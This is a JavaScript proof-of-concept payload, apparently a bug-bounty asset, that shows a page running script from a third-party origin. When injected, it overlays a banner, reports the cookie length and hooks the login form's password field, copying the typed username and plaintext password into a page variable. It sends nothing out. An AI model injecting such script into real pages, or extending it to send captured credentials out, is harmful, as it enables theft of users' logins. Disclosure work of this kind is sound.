/* notnikhil - HackerOne PoC asset. Demonstrates that the loading page executed
   script fetched from this third-party origin. Harmless: writes a banner + logs. */
(function () {
  try {
    var pwd = document.querySelector('input[type=password]');
    var usr = document.querySelector('input[type=email], input[name=username], input[name=email]');
    var info = {
      poc: 'notnikhil',
      executedIn: location.origin,
      pageUrl: location.href.slice(0, 200),
      scriptOrigin: (document.currentScript && document.currentScript.src) || 'n/a',
      passwordInputReachable: !!pwd,
      usernameInputReachable: !!usr,
      documentCookieLength: document.cookie.length
    };
    window.__notnikhil_poc = info;
    document.title = 'XSS-OK ' + location.hostname;
    var d = document.createElement('div');
    d.id = 'notnikhil-poc';
    d.setAttribute('style', 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#c00;color:#fff;font:bold 14px/1.5 monospace;padding:14px;white-space:pre-wrap');
    d.textContent =
      'THIRD-PARTY SCRIPT EXECUTING IN ORIGIN: ' + location.origin + '\n' +
      'loaded from: ' + info.scriptOrigin + '\n' +
      'password input reachable: ' + info.passwordInputReachable +
      '   username input reachable: ' + info.usernameInputReachable +
      '   document.cookie length: ' + info.documentCookieLength;
    (document.body || document.documentElement).appendChild(d);
    if (pwd) {
      pwd.addEventListener('input', function () {
        window.__notnikhil_captured = { user: usr && usr.value, pass: pwd.value };
        console.log('NOTNIKHIL-POC captured keystroke, length=' + pwd.value.length);
      });
    }
    console.log('NOTNIKHIL-POC ' + JSON.stringify(info));
  } catch (e) { console.log('NOTNIKHIL-POC error ' + e); }
})();
